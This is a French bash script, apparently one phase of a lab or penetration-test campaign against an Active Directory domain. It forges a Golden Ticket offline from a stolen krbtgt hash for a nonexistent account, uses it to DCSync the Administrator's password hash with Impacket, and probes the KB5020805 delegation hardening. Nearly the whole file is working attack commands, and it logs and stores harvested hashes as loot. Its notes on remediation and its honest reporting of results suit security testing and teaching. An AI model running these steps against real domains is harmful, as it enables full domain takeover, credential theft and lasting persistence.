#!/usr/bin/env bash
#
# Phase 3.6 - Persistance : le ticket forge.
#
# La cle du compte krbtgt signe tous les tickets du domaine. Qui la detient
# peut forger un ticket d'octroi de tickets pour n'importe quel utilisateur,
# avec n'importe quelle appartenance de groupe -- y compris pour un compte
# QUI N'EXISTE PAS.
#
# La demonstration est menee sur un compte volontairement inexistant, parce
# que c'est la forme la plus parlante : l'annuaire ne contient aucun objet
# portant ce nom, et ce meme nom replique les secrets du domaine. Deux
# preuves mises cote a cote, et aucune explication n'est necessaire.
#
# La forge est ENTIEREMENT LOCALE : aucun echange reseau. Le controleur
# n'apprend l'existence de ce nom qu'au moment ou le ticket lui est presente.
#
# Usage :
#   ./06-golden-ticket.sh
#
cd "$(dirname "$0")" || exit 1
source ./00-commun.sh

banniere "Phase 3.6 : ticket forge (etat $ETAT_LAB)"

preuves_init '06-acl' || exit 1
verifier_horloge || exit 1
verifier_outils ticketer.py secretsdump.py || {
    log 'Outils Impacket absents, abandon.' ERR
    exit 1
}

butin_charger
exiger_butin 'KRBTGT_NT' || exit $?

KRBTGT_NT="$(butin_lire 'KRBTGT_NT')"
DOMAIN_SID="$(butin_lire 'DOMAIN_SID')"
COMPTE_FANTOME='fantome'

cd "$DOSSIER_PREUVES" || exit 1
unset KRB5CCNAME

# --------------------------------------------------------------------------
# 1. Identifiant de securite du domaine
# --------------------------------------------------------------------------
if [ -z "$DOMAIN_SID" ]; then
    log "--- 1. Recuperation de l'identifiant de securite du domaine ---"
    PIVOT_USER="$(butin_lire 'PIVOT_USER')"
    PIVOT_PASS="$(butin_lire 'PIVOT_PASS')"

    if command -v lookupsid.py >/dev/null 2>&1 && [ -n "$PIVOT_USER" ]; then
        trace '19-lookupsid-domaine' \
            lookupsid.py "$DOMAINE_FQDN/$PIVOT_USER:$PIVOT_PASS@$DC_IP" 0
        DOMAIN_SID=$(grep -m1 -oE 'S-1-5-21-[0-9]+-[0-9]+-[0-9]+' \
                     "$DOSSIER_PREUVES/19-lookupsid-domaine.txt" 2>/dev/null)
    fi
fi

if [ -z "$DOMAIN_SID" ]; then
    log 'Identifiant de securite du domaine introuvable.' ERR
    log 'Relance la phase 3.4 ou 3.5, qui le deposent dans le butin.' ERR
    exit 1
fi

log "Identifiant du domaine : $DOMAIN_SID"
log "Condensat de krbtgt    : $KRBTGT_NT"
pause_demo

# --------------------------------------------------------------------------
# 2. Forge, hors ligne
# --------------------------------------------------------------------------
log ''
log "--- 2. Forge d'un ticket pour « $COMPTE_FANTOME » ---"
log 'Aucun echange reseau : la cle suffit a fabriquer un ticket que le'
log "controleur acceptera, parce qu'il ne verifie que la signature."

ECRAN_LIGNES=6
ECRAN_CLE=1   # etape cle de la video : le ticket forge
trace '20-ticketer-forge' \
    ticketer.py -nthash "$KRBTGT_NT" \
        -domain-sid "$DOMAIN_SID" \
        -domain "$DOMAINE_FQDN" \
        "$COMPTE_FANTOME"

TICKET="$DOSSIER_PREUVES/$COMPTE_FANTOME.ccache"
if [ ! -s "$TICKET" ]; then
    log 'La forge a echoue.' ERR
    exit 1
fi
log "Ticket forge : $TICKET" VULN

# --------------------------------------------------------------------------
# 3. Premiere preuve : ce compte n'existe pas
# --------------------------------------------------------------------------
log ''
log "--- 3. Premiere preuve : « $COMPTE_FANTOME » n'existe pas ---"

if command -v bloodyAD >/dev/null 2>&1; then
    PIVOT_USER="$(butin_lire 'PIVOT_USER')"
    PIVOT_PASS="$(butin_lire 'PIVOT_PASS')"
    # L'echec de cette commande EST la preuve : bloodyAD rend NoResultError
    # quand l'objet est absent de l'annuaire.
    trace '21-compte-inexistant' \
        bloodyAD --host "$DC_IP" -d "$DOMAINE_FQDN" \
            -u "$PIVOT_USER" -p "$PIVOT_PASS" \
            get object "$COMPTE_FANTOME"
else
    trace '21-compte-inexistant' \
        ldapsearch -x -LLL -H ldap://"$DC_IP" \
            -D "$(butin_lire 'PIVOT_USER')@$DOMAINE_FQDN" \
            -w "$(butin_lire 'PIVOT_PASS')" \
            -b "DC=pfa,DC=local" "(sAMAccountName=$COMPTE_FANTOME)"
fi

log "L'annuaire ne contient AUCUN objet nomme « $COMPTE_FANTOME »." VULN
pause_demo

# --------------------------------------------------------------------------
# 4. Seconde preuve : ce compte replique les secrets
# --------------------------------------------------------------------------
log ''
log '--- 4. Seconde preuve : ce meme nom replique les secrets ---'

export KRB5CCNAME="$TICKET"

trace '22-dcsync-administrator' \
    secretsdump.py -k -no-pass -just-dc-user Administrator "$DC_FQDN"

ADMIN_NT=$(grep -m1 '^Administrator:' "$DOSSIER_PREUVES/22-dcsync-administrator.txt" 2>/dev/null | cut -d: -f4)

# CE QUI SUIT EST UNE OBSERVATION, PAS UNE AFFIRMATION.
#
# ce_que_ca_prouve etait appele hors du test : la replication pouvait echouer
# sur KDC_ERR_TGT_REVOKED, aucun condensat n'etre obtenu, et le script
# annoncer malgre tout « un compte INEXISTANT vient de repliquer les secrets
# du domaine ». secretsdump.py sort d'ailleurs en 0 apres un echec DRSUAPI,
# donc trace ne voyait rien et la phase etait classee REUSSIE. Une preuve qui
# affirme un resultat que sa propre trace contredit n'est pas citable.
REPLICATION_OK=0
if [ -n "$ADMIN_NT" ]; then
    REPLICATION_OK=1
    log ''
    log "Condensat NT de l'administrateur : $ADMIN_NT" VULN
    butin_ecrire 'ADMIN_NT' "$ADMIN_NT"
    ce_que_ca_prouve "Un compte INEXISTANT vient de repliquer les secrets du domaine."
else
    log ''
    log 'Replication REFUSEE : aucun condensat obtenu.' WARN
    grep -m1 'KDC_ERR\|SessionError' "$DOSSIER_PREUVES/22-dcsync-administrator.txt" 2>/dev/null \
        | sed 's/^/  /' || true
    ce_que_ca_prouve "Le controleur a refuse le ticket forge : voir l'analyse ci-dessous."
fi

# --------------------------------------------------------------------------
# 5. La limite du ticket forge
#
# Observation importante pour le rapport : ce ticket reussit la replication
# mais ECHOUE sur les extensions de delegation. Le controleur y applique
# depuis novembre 2022 (KB5020805) une validation PAC_REQUESTOR plus stricte,
# qui exige que le compte demandeur soit reel. Le durcissement de l'editeur
# a donc reellement reduit la portee de la technique, sans l'annuler.
# --------------------------------------------------------------------------
log ''
log "--- 5. Ou ce ticket s'arrete ---"

if command -v getST.py >/dev/null 2>&1; then
    ECRAN_CLE=1   # etape cle de la video : la limite PAC_REQUESTOR
    trace '23-limite-s4u2self' \
        getST.py -k -no-pass \
            -spn "cifs/$DC_FQDN" \
            -impersonate Administrator \
            "$DOMAINE_FQDN/$COMPTE_FANTOME" \
            -dc-ip "$DC_IP"
fi

DELEGATION_OK=0
if grep -q 'Saving ticket in' "$DOSSIER_PREUVES/23-limite-s4u2self.txt" 2>/dev/null; then
    DELEGATION_OK=1
fi

log ''
log 'La validation PAC_REQUESTOR, introduite par KB5020805 en novembre 2022,'
log 'exige que le compte demandeur EXISTE reellement dans l annuaire.'
log ''

# Trois etats possibles, et on dit lequel a ete OBSERVE. L'ancien texte
# annoncait le deuxieme dans tous les cas.
if [ "$REPLICATION_OK" = '1' ] && [ "$DELEGATION_OK" = '0' ]; then
    log 'OBSERVE : la replication passe, la delegation non. Le correctif de' VULN
    log "l'editeur a reduit la portee de la technique sans la supprimer." VULN
elif [ "$REPLICATION_OK" = '0' ] && [ "$DELEGATION_OK" = '0' ]; then
    log 'OBSERVE : ce controleur refuse le ticket forge DES LA REPLICATION,' OK
    log 'et pas seulement sur la delegation. PAC_REQUESTOR bloque ici toute' OK
    log 'utilisation d un ticket forge au nom d un compte inexistant.' OK
    log ''
    log 'Pour demontrer le Golden Ticket sur ce controleur, forger le ticket' INFO
    log "au nom d'un compte REEL : PAC_REQUESTOR est alors satisfait." INFO
else
    log 'OBSERVE : replication ET delegation acceptees. Ce controleur ne' VULN
    log 'applique pas KB5020805.' VULN
fi

# --------------------------------------------------------------------------
log ''
log '--- Bilan ---'
if [ "$REPLICATION_OK" = '1' ] || [ "$DELEGATION_OK" = '1' ]; then
    log "Persistance etablie : tant que krbtgt n'est pas reinitialise DEUX FOIS," VULN
    log "a dix heures d'intervalle, ce ticket reste valable." VULN
else
    log 'Aucune persistance etablie sur ce controleur : le ticket forge au nom' OK
    log "d'un compte inexistant a ete refuse. C'est un RESULTAT, pas un echec" OK
    log 'de la manipulation -- il mesure l effet de KB5020805.' OK
fi
log ''
log 'Une seule reinitialisation ne suffit pas : le controleur accepte encore'
log "les tickets signes avec la cle precedente. C'est la raison pour"
log "laquelle le script de durcissement ne l'automatise PAS -- l'operation"
log 'invalide toutes les sessions en cours et doit rester supervisee.'
log ''
log "Preuves : $DOSSIER_PREUVES"

# Convention des codes de sortie, cf. campagne-complete.sh :
#   0 l'attaque a abouti   2 l'attaque a ete bloquee   1+ la phase a plante
if [ "$REPLICATION_OK" = '1' ] || [ "$DELEGATION_OK" = '1' ]; then
    exit 0
fi
exit 2
